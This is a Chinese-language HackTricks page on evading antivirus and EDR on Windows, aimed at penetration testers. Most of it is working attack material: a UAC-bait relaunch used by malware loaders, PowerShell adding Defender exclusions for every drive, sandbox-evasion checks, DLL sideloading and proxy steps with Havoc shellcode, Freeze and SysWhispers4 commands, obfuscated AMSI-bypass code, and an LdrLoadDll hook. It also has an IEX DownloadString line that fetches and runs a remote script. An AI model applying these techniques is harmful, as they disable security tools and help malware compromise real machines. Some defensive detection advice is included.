# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>绕过防病毒软件（AV）

{{#include ../banners/hacktricks-training.md}}

**本页面最初由** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>停止 Defender

- [defendnot](https://github.com/es3n1n/defendnot)：一种阻止 Windows Defender 运行的工具。
- [no-defender](https://github.com/es3n1n/no-defender)：一种通过伪装成另一款防病毒软件来阻止 Windows Defender 运行的工具。
- [如果你是管理员，则禁用 Defender](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>篡改 Defender 之前，用安装程序式的 UAC 提示诱骗用户

伪装成游戏作弊工具的公开加载器通常会以未签名的 Node.js/Nexe 安装程序形式传播，先**请求用户提升权限**，然后才削弱 Defender。流程很简单：

1. 使用 `net session` 检查是否处于管理员上下文。只有调用者拥有管理员权限时，该命令才会成功，因此如果失败，就说明加载器以标准用户身份运行。
2. 立即使用 `RunAs` 动词重新启动自身，在保留原始命令行的同时触发预期的 UAC 同意提示。

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

受害者已经相信自己正在安装“破解”软件，因此通常会接受提示，从而赋予恶意软件修改 Defender 策略所需的权限。<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>使用 `MpPreference` 为每个驱动器号设置全面排除项

获得提升的权限后，GachiLoader 风格的攻击链会尽可能扩大 Defender 的盲区，而不是直接禁用服务。加载器首先终止图形界面监视进程（`taskkill /F /IM SecHealthUI.exe`），然后添加**范围极广的排除项**，让每个用户配置文件、系统目录和可移动磁盘都无法接受扫描：

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

关键观察：

- 循环会遍历所有已挂载的文件系统（D:\, E:\, USB 存储设备等），因此**今后放到磁盘任何位置的载荷都会被忽略**。
- 对 `.sys` 扩展名的排除具有前瞻性——攻击者保留了以后加载未签名驱动程序的选项，无需再次触碰 Defender。
- 所有更改都写入 `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`，后续阶段可以据此确认排除项仍然有效，或扩展排除范围，而无需再次触发 UAC。

由于 Defender 服务并未停止，粗略的运行状况检查仍会报告“防病毒软件处于活动状态”，尽管实时检测根本不会扫描这些路径。<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**防病毒规避方法**

目前，防病毒软件会采用不同方法来判断文件是否恶意，包括静态检测、动态分析，以及更高级的 EDR 所采用的行为分析。

### <span class="translation-source-anchor" id="static-detection"></span>**静态检测**

静态检测通过标记二进制文件或脚本中已知的恶意字符串或字节数组来实现，也会从文件本身提取信息（例如文件描述、公司名称、数字签名、图标、校验和等）。这意味着，使用已知的公开工具更容易被发现，因为这些工具很可能已经经过分析并被标记为恶意。有几种方法可以绕过这类检测：

- **加密**

如果对二进制文件进行加密，AV 就无法检测到你的程序，但你需要某种加载器来解密并在内存中运行程序。

- **混淆**

有时，你只需更改二进制文件或脚本中的一些字符串，就能绕过 AV 检测；但具体要看你想混淆什么，这可能会耗费大量时间。

- **自定义工具**

如果开发自己的工具，就不会有已知的恶意特征签名，但这需要投入大量时间和精力。

> [!TIP]
> 检查 Windows Defender 静态检测的一种好方法是使用 [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck)。它会将文件拆分成多个片段，然后让 Defender 分别扫描每个片段，这样就能准确指出二进制文件中哪些字符串或字节被标记。

我强烈推荐你看看这个关于实战 AV 规避的 [YouTube 播放列表](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf)。

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>针对静态分类器的离线 PE 特征测试

打包或加密后的有效载荷字节只是静态分类器的输入之一。EMBER2024 会提取 PE 特征，包括导入项、导出项、节、标头和 Authenticode 数据。<sup>[[48]](#references)</sup>在一次加载器实验中， 添加 141 个看似无害的导入项，使 EMBER2024 的恶意评分降低了 93%；而与恶意软件相关的导入项则提高了评分。这是针对该模型和这些样本得出的结果，并不能可靠地绕过某个特定 AV/EDR 产品。<sup>[[50]](#references)</sup>

对于经授权的加载器测试，应保持有效载荷和执行路径不变，每个变体只更改一个预期的构建变量，并离线比较评分。检查生成的 PE 特征，因为构建变更可能影响多个特征组。<sup>[[49]](#references)[[50]](#references)</sup>要让预期的导入项保留在 IAT 中，应在可达代码中调用所选的 Win32 API。应改变所选 API，并在不同构建中分散调用点，而不是创建固定的伪装函数，以免它成为特征签名。该实验还报告称，有效的代码签名、导出项以及更多可扩大 `.pdata` 的函数都能降低评分；无效签名影响很小，而 `.pdata` 的影响也很小。<sup>[[50]](#references)</sup>

`thrember` 软件包提供特征提取功能和基准模型。安装后，在已有的 `models` 目录下使用 `thrember.download_models("models")`，然后从该目录的上级目录运行评分器：下载辅助函数会更改当前工作目录。PE 分类器可以为某个目录中的构建版本评分，而无需将其提交给扫描服务：<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

比较期间应保持模型和特征提取器的版本不变。离线评分较低，只能说明该分类器对变更后的二进制文件的反应；这并不能证明它能躲过行为分析、仿真 或供应商使用的不同模型。<sup>[[49]](#references)[[50]](#references)</sup>关于[虚拟化有效载荷中逐构建变形和外层二进制伪装](virtualized-payload-execution.md#camouflaging-the-outer-go-executable)，请参阅单独的执行模型。

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**动态分析**

动态分析是指杀毒软件在沙箱中运行你的二进制文件，并监视恶意活动（例如尝试解密并读取浏览器密码、对 LSASS 执行内存转储等）。这部分可能稍微棘手一些，不过你可以通过以下方法绕过沙箱。

- **执行前休眠**根据具体实现方式，这可能是绕过杀毒软件动态分析的绝佳方法。杀毒软件必须在很短的时间内扫描文件，以免影响用户的工作流程，因此，长时间休眠会干扰对二进制文件的分析。问题在于，许多杀毒软件的沙箱可以根据具体实现方式跳过休眠。
- **检查计算机资源**沙箱通常可用资源很少（例如 RAM 不到 2GB），否则可能会拖慢用户的计算机。你也可以发挥创意，例如检查 CPU 温度，甚至风扇转速，因为沙箱未必实现了这些功能。
- **针对特定计算机的检查**如果你想针对加入了“contoso.local”域的用户工作站，可以检查计算机所属的域是否与你指定的域匹配；如果不匹配，就让程序退出。

事实证明，Microsoft Defender 沙箱计算机的名称是 HAL9TH。因此，你可以在恶意软件引爆前检查计算机名称；如果名称与 HAL9TH 匹配，就说明你处于 Defender 沙箱中，此时可以让程序退出。

<figure><img src="../images/image (209).png" alt=""><figcaption><p>来源：<a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

来自[@mgeeky](https://twitter.com/mariuszbit)的其他一些对抗沙箱的实用建议

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Red Team VX Discord</a> #malware-dev 频道</p></figcaption></figure>

正如我们在本文前面所说，**公开工具**最终都会**被检测到**，所以你应该问自己一个问题：

例如，如果你想转储 LSASS，**真的非得使用 mimikatz 吗**？还是可以用一个不太知名、同样能转储 LSASS 的其他项目？

后一种可能才是正确答案。以 mimikatz 为例，它可能是被杀毒软件和 EDR 标记最多的恶意软件之一，甚至就是最多的那个。尽管这个项目本身非常出色，但要借助它绕过杀毒软件却十分棘手。因此，只需寻找能够实现你目标的替代方案。

> [!TIP]
> 修改载荷以实现规避时，务必在 Defender 中**关闭自动提交样本**；还有，请认真对待：如果你的目标是长期实现规避，**切勿上传到 VIRUSTOTAL**。如果你想确认载荷是否会被某款特定杀毒软件检测到，请在虚拟机中安装它，尝试关闭自动提交样本，然后在那里进行测试，直到结果令你满意为止。

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE 与 DLL

只要条件允许，就应始终**优先使用 DLL 来规避检测**。根据我的经验，DLL 文件通常**更不容易被检测到**，受到的分析也更少，因此在某些情况下，这是个非常简单的避检技巧（当然，前提是你的载荷能够以 DLL 的形式运行）。

如图所示，Havoc 的 DLL 载荷在 antiscan.me 上的检测率为 4/26，而 EXE 载荷的检测率为 7/26。

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>antiscan.me 上普通 Havoc EXE 载荷与普通 Havoc DLL 载荷的对比</p></figcaption></figure>

接下来，我们将介绍一些可以用于 DLL 文件的技巧，让它们更加隐蔽。

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL 侧载与代理

**DLL 侧载**利用加载器采用的 DLL 搜索顺序，将受害者应用程序与恶意载荷放在一起。

你可以使用 [Siofra](https://github.com/Cybereason/siofra) 和以下 PowerShell 脚本，查找容易受到 DLL 侧载攻击的程序：

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

此命令将输出“C:\Program Files\\”中易受 DLL 劫持影响的程序列表，以及它们尝试加载的 DLL 文件。

我强烈建议你**亲自探索可被 DLL 劫持/侧载的程序**。如果操作得当，这项技术相当隐蔽；但如果使用公开已知的 DLL 侧载程序，就很容易被发现。

仅仅放置一个名称与程序预期加载的 DLL 相同的恶意 DLL，并不会加载你的有效载荷，因为程序预期该 DLL 中包含一些特定函数。要解决这个问题，我们将使用另一种称为**DLL 代理/转发**的技术。

**DLL 代理**会将程序发出的调用从代理（恶意）DLL 转发到原始 DLL，从而保留程序的功能，同时让我们能够处理有效载荷的执行。

我将使用 [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) 项目，该项目来自 [@flangvik](https://twitter.com/Flangvik/)

以下是我执行的步骤：

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

最后一条命令会生成两个文件：一个 DLL 源代码模板，以及重命名后的原始 DLL。

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

结果如下：

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

我们的 shellcode（使用 [SGN](https://github.com/EgeBalci/sgn) 编码）和代理 DLL 在 [antiscan.me](https://antiscan.me)!上的检测率均为 0/26。我认为这算是成功了。

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> 我**强烈建议**你观看 [S3cur3Th1sSh1t 的 Twitch 直播回放](https://www.twitch.tv/videos/1644171543)，了解 DLL 侧载；也可以观看 [ippsec 的视频](https://www.youtube.com/watch?v=3eROsG_WNpE)，进一步深入了解我们讨论的内容。

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>滥用转发导出（ForwardSideLoading）

Windows PE 模块可以导出实际上是“转发器”的函数：导出项不指向代码，而是包含一个形如 `TargetDll.TargetFunc` 的 ASCII 字符串。当调用方解析该导出项时，Windows 加载器会：

- 如果尚未加载，则加载 `TargetDll`
- 从中解析出 `TargetFunc`

需要理解的关键行为：
- 如果 `TargetDll` 是 KnownDLL，它将从受保护的 KnownDLLs 命名空间提供（例如 ntdll、kernelbase、ole32）。<sup>[[15]](#references)</sup>
- 如果 `TargetDll` 不是 KnownDLL，则会使用常规 DLL 搜索顺序，其中包括执行转发解析的模块所在目录。

这就形成了一种间接侧载原语：找到一个将函数转发到非 KnownDLL 模块名称的已签名 DLL，然后将该已签名 DLL 与一个由攻击者控制、名称与转发目标模块完全相同的 DLL 放在同一目录中。调用转发导出时，加载器会解析该转发并从同一目录加载你的 DLL，从而执行其 DllMain。<sup>[[13]](#references)</sup>

Windows 11 上观察到的示例：

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` 不是 KnownDLL，因此会通过常规搜索顺序解析。

概念验证（复制粘贴）：
1) 将已签名的系统 DLL 复制到一个可写文件夹
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) 在同一文件夹中放入恶意的 `NCRYPTPROV.dll`。只需一个最精简的 DllMain 即可实现代码执行；要触发 DllMain，无需实现被转发的函数。
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) 使用经过签名的 LOLBin 触发转发：
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

观察到的行为：
- rundll32（已签名）加载并列于同一目录的 `keyiso.dll`（已签名）
- 解析 `KeyIsoSetAuditingInterface` 时，加载器会跟随转发至 `NCRYPTPROV.SetAuditingInterface`
- 随后，加载器从 `C:\test` 加载 `NCRYPTPROV.dll` 并执行其 `DllMain`
- 如果未实现 `SetAuditingInterface`，只有在 `DllMain` 已运行之后，才会出现“缺少 API”错误

排查提示：
- 重点关注目标模块不是 KnownDLL 的转发导出。KnownDLL 列在 `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs` 下。
- 可以使用以下工具枚举转发导出：
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- 请参阅 Windows 11 转发器清单以查找候选项：https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

检测/防御建议：
- 监控 LOLBin（例如 rundll32.exe）从非系统路径加载已签名 DLL，随后又从该目录加载同名的非 KnownDLL
- 针对如下进程/模块链发出警报：`rundll32.exe` → 非系统路径中的 `keyiso.dll` → 用户可写路径下的 `NCRYPTPROV.dll`
- 强制实施代码完整性策略（WDAC/AppLocker），并禁止在应用程序目录中同时具备写入和执行权限

## <span class="translation-source-anchor" id="freeze"></span>[**冻结**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

你可以使用 Freeze 以隐蔽方式加载并执行 shellcode。

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> 规避技术就像猫鼠游戏，今天有效的方法明天可能就会被检测到，因此切勿只依赖一种工具；如果可以，尝试串联多种规避技术。

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>直接/间接系统调用与 SSN 解析（SysWhispers4）

EDR 通常会在 `ntdll.dll` 系统调用桩上设置**用户模式内联钩子**。要绕过这些钩子，可以生成**直接**或**间接**系统调用桩，以加载正确的 **SSN**（系统服务编号），并在不执行被钩住的导出入口点的情况下切换到内核模式。<sup>[[32]](#references)</sup>

**调用选项：**
- **直接（嵌入式）**：在生成的桩中发出 `syscall`/`sysenter`/`SVC #0` 指令（不会命中 `ntdll` 导出）。
- **间接**：跳转到 `ntdll` 中现有的 `syscall` gadget，使内核模式切换看起来像是源自 `ntdll`（有助于规避基于启发式的检测）；**随机间接**则会在每次调用时从一个 gadget 池中随机选择。
- **寻蛋（Egg-hunt）**：避免在磁盘上嵌入静态的 `0F 05` 操作码序列；在运行时解析系统调用序列。

**抗钩子 SSN 解析策略：**
- **FreshyCalls（按 VA 排序）**：按虚拟地址对系统调用存根排序来推断 SSN，而不是读取存根字节。
- **SyscallsFromDisk**：映射干净的 `\KnownDlls\ntdll.dll`，从其 `.text` 中读取 SSN，然后解除映射（绕过所有内存钩子）。
- **RecycledGate**：将按 VA 排序推断 SSN 与操作码验证结合起来；存根干净时进行验证，若被挂钩则回退到 VA 推断。
- **硬件断点**：在 `syscall` 指令处设置 DR0，并使用 VEH 在运行时从 `EAX` 捕获 SSN，无需解析被挂钩的字节。

SysWhispers4 使用示例：
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

解析干净的 x64 `ntdll` 系统调用导出以获取 SSN 时，同时接受 `4C 8B D1 B8`（`mov r10, rcx; mov eax, imm32`）以及前面带有 `F3 0F 1E FA`（`endbr64`）的相同指令序列。后者是带 CET 前缀的存根：假定 SSN 总是在固定偏移处的解析器会漏掉它。如果间接系统调用初始化失败，加载器回退到 `GetProcAddress`，通过这些导出进行的调用可能再次遇到用户模式钩子。<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>`tprtdll.dll` 中的备用系统调用导出

该项目报告称，`tprtdll.dll` 是一个由 Microsoft 签名的 DLL，在 Windows 11 build 26100 及更高版本中位于 `C:\Windows\System32\`。它的代码地址与 `ntdll.dll` 不同，因此，只修改 `ntdll` 系统调用入口点的钩子不会修改其对应的 `tprtdll` 存根。与上述 SSN 解析方法不同，此方法会加载 `tprtdll.dll`，并通过 `GetProcAddress` 直接调用可用的 `Nt*` 或 `Zw*` 导出。请确认 DLL 和所需导出存在，并使用适当的 NT 函数原型。<sup>[[55]](#references)</sup>

自注入 PoC 使用 `tprtdll!NtAllocateVirtualMemoryEx` 分配 RW 内存，用 `memcpy` 复制字节，再通过 `tprtdll!ZwProtectVirtualMemory` 将内存区域改为 RX， 并通过 `tprtdll!RtlCreateUserThread` 启动线程。<sup>[[56]](#references)</sup>跨进程变体需要可访问的目标进程句柄，并使用 `WriteProcessMemory` 进行复制。<sup>[[57]](#references)</sup> 项目的导出清单中没有 `NtOpenProcess`、`NtWriteVirtualMemory` 和 `NtCreateThreadEx`，因此并非所有注入操作都能使用备用导出。<sup>[[55]](#references)</sup>

该 PoC 并未证明 `RtlCreateUserThread` 是直接系统调用存根，也未证明仅仅因为从 `tprtdll` 解析了该导出，其内部调用就能避开 `ntdll` 钩子。<sup>[[56]](#references)</sup> 跨进程示例还嵌入了在注入器中解析出的 `WinExec` 和 `ExitThread` 地址；这些地址必须在目标进程中有效，示例中的载荷才能正常工作。<sup>[[57]](#references)</sup>

这只能绕过局限于相应 `ntdll` 导出的钩子；它无法隐藏系统调用，躲避内核级监控。<sup>[[55]](#references)</sup>如果要采用一种避免远程写入和创建新线程的注入方式， 请参阅[线程名称调用与等待线程劫持](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md)。

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI（反恶意软件扫描接口）

创建 AMSI 是为了防止“[无文件恶意软件](https://en.wikipedia.org/wiki/Fileless_malware)”。最初，AV 只能扫描**磁盘上的文件**，因此，如果能设法**直接在内存中**执行载荷，AV 就无法阻止，因为它没有足够的可见性。

AMSI 功能已集成到 Windows 的以下组件中。

- 用户帐户控制（UAC）（提升 EXE、COM、MSI 或 ActiveX 安装的权限）
- PowerShell（脚本、交互式使用和动态代码求值）
- Windows 脚本宿主（wscript.exe 和 cscript.exe）
- JavaScript 和 VBScript
- Office VBA 宏

它能够以未加密且未混淆的形式公开脚本内容，让防病毒解决方案检查脚本行为。

运行 `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` 会在 Windows Defender 中触发以下警报。

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

注意它会先加上 `amsi:`，然后是运行该脚本的可执行文件路径；此处为 powershell.exe

我们没有将任何文件写入磁盘，但仍因 AMSI 而在内存中被检测到。

此外，从 **.NET 4.8** 开始，C# 代码也会经过 AMSI 检查。这甚至会影响用于加载内存中执行内容的 `Assembly.Load(byte[])`。因此，如果想在内存中执行并规避 AMSI，建议使用较低版本的 .NET（例如 4.7.2 或更低版本）。

有几种方法可以绕过 AMSI：

- **混淆**

由于 AMSI 主要依靠静态检测，因此修改要加载的脚本可能是规避检测的有效方法。

但是，AMSI 能够对脚本进行反混淆，即使脚本包含多层混淆也是如此，因此具体做法不同，混淆也可能不是好选择。这使得规避检测并非易事。不过，有时只需更改几个变量名就能奏效，因此要看具体内容被标记的程度。

- **绕过 AMSI**

由于 AMSI 是通过将 DLL 加载到 powershell（以及 cscript.exe、wscript.exe 等）的进程中实现的，因此即使以非特权用户身份运行，也很容易对其进行篡改。由于 AMSI 实现中的这一缺陷，研究人员发现了多种规避 AMSI 扫描的方法。

**强制触发错误**

强制 AMSI 初始化失败（amsiInitFailed）会导致当前进程不启动扫描。最初，这一方法由 [Matt Graeber](https://twitter.com/mattifestation) 披露，微软随后开发了一个特征码，以防止其被广泛使用。

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

只需一行 PowerShell 代码，就能让当前 PowerShell 进程中的 AMSI 失效。当然，这一行代码本身已被 AMSI 标记，因此需要进行一些修改才能使用这种技术。

下面是我从这个 [Github Gist](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db) 中摘取并修改过的 AMSI 绕过代码。

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

请注意，这篇文章发布后，这段代码很可能会被标记，因此如果你打算保持不被检测到，就不应发布任何代码。

**内存补丁**

这项技术最初由 [@RastaMouse](https://twitter.com/_RastaMouse/) 发现，涉及查找 amsi.dll 中“AmsiScanBuffer”函数（负责扫描用户提供的输入）的地址 并将其覆盖为返回 E_INVALIDARG 代码的指令。这样，实际扫描的结果就会返回 0，而这会被解释为干净结果。

> [!TIP]
> 请阅读 [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/)，了解更详细的说明。

此外，还有许多其他技术可用于通过 PowerShell 绕过 AMSI；请查看[**此页面**](basic-powershell-for-pentesters/index.html#amsi-bypass)和[**此代码库**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell)，了解更多信息。

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>通过不匹配的 AST 节点进行 PowerShell ScriptBlock 伪装

PowerShell `ScriptBlockAst` 可以将一个已解析代码块的**源范围**与另一个代码块的**可执行 `EndBlock`** 组合起来。<sup>[[58]](#references)[[59]](#references)</sup> AMSI 和脚本块日志记录可能会收到 良性源范围，而 PowerShell 编译替换后的语句。<sup>[[58]](#references)</sup>与上述 `amsi.dll` 补丁不同，这种方法不会修改 AMSI。<sup>[[58]](#references)</sup>这种不匹配仅适用于特制的脚本块， 而不适用于进程中后续运行的脚本。<sup>[[58]](#references)</sup>

下面这个无害示例构造了这种不匹配并调用结果。源范围显示 `Hello`；复制来的结束块却运行 `World`。<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

已发布的 PowerShell 代码片段会构造 `$sb`，但**不会**调用它；要在这个独立示例中展示这种不匹配，需要使用 `& $sb`。其中未使用的 `System.Net.WebClient` 初始化并不属于 AST 机制。<sup>[[59]](#references)[[60]](#references)</sup>脚本块日志记录可能会记录误导性文本， 但模块日志记录仍可能暴露实际运行的命令。<sup>[[58]](#references)[[60]](#references)</sup>这并不能完全绕过日志记录。单独的[PowerShell 模块和 cmdlet 解析示例](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions)有不同的前提条件。

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>AMSI COM 扫描指针重定向，而非修补 `AmsiScanBuffer`

另一种进程本地绕过方式不会改动 `AmsiScanBuffer` 入口点。据报告，在 64 位 .NET 加载器中，会通过 CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec` 创建一个 AMSI COM 对象；`Marshal.GetIUnknownForObject()` 会返回接口指针，其偏移 `0x18` 处的虚函数表槽位被用作扫描调用目标。加载器使用一段简短的 x64 存根代码修补 `Console.Clear()` 的原生指针，通过 `VirtualProtect()` 将该虚函数表项改为指向存根代码，随后恢复原始页面保护属性。这要求指针宽度为 64 位且 COM 布局符合预期；这并非适用于任意 AMSI 接口或版本的通用偏移量。较早观察到的阶段包括[已签名的 AppDomainManager 旁加载](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget)和 [RESX 反序列化](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)。<sup>[[51]](#references)</sup>

观察到的存根字节为 `41 C7 00 01 00 00 00 33 C0 C3`：它将 **1** 写入 `r8` 指向的结果指针，并在 `eax` 中返回 **0**。因此，报告中声称扫描结果为 `AMSI_RESULT_CLEAN` (0) 的说法，混淆了 `S_OK` 返回值与输出枚举值。按照文档中 `AMSI_RESULT` 的顺序，结果 **1** 表示 `AMSI_RESULT_NOT_DETECTED`；它仍低于检测阈值。<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>通过阻止 amsi.dll 加载来拦截 AMSI（LdrLoadDll 钩子）

只有在 `amsi.dll` 加载到当前进程后，AMSI 才会初始化。一种可靠且与语言无关的绕过方法，是在 `ntdll!LdrLoadDll` 上设置用户态钩子；当请求的模块为 `amsi.dll` 时，钩子返回错误。这样一来，AMSI 就不会加载，该进程也不会进行任何扫描。<sup>[[23]](#references)</sup>

实现概要（x64 C/C++ 伪代码）：
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
备注
- 同样适用于 PowerShell、WScript/CScript 和自定义加载器（即任何原本会加载 AMSI 的程序）。
- 配合通过 stdin 输入脚本（`PowerShell.exe -NoProfile -NonInteractive -Command -`），以避免留下冗长的命令行痕迹。
- 据悉，加载器会通过 LOLBin 执行（例如 `regsvr32` 调用 `DllRegisterServer`）。

工具 **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** 也能生成用于绕过 AMSI 的脚本。
工具 **[https://amsibypass.com/](https://amsibypass.com/)** 也能生成用于 绕过 AMSI 的脚本，通过随机化用户自定义函数、变量和字符表达式来规避特征检测，并随机改变 PowerShell 关键字的大小写以规避检测。

**移除检测到的特征**

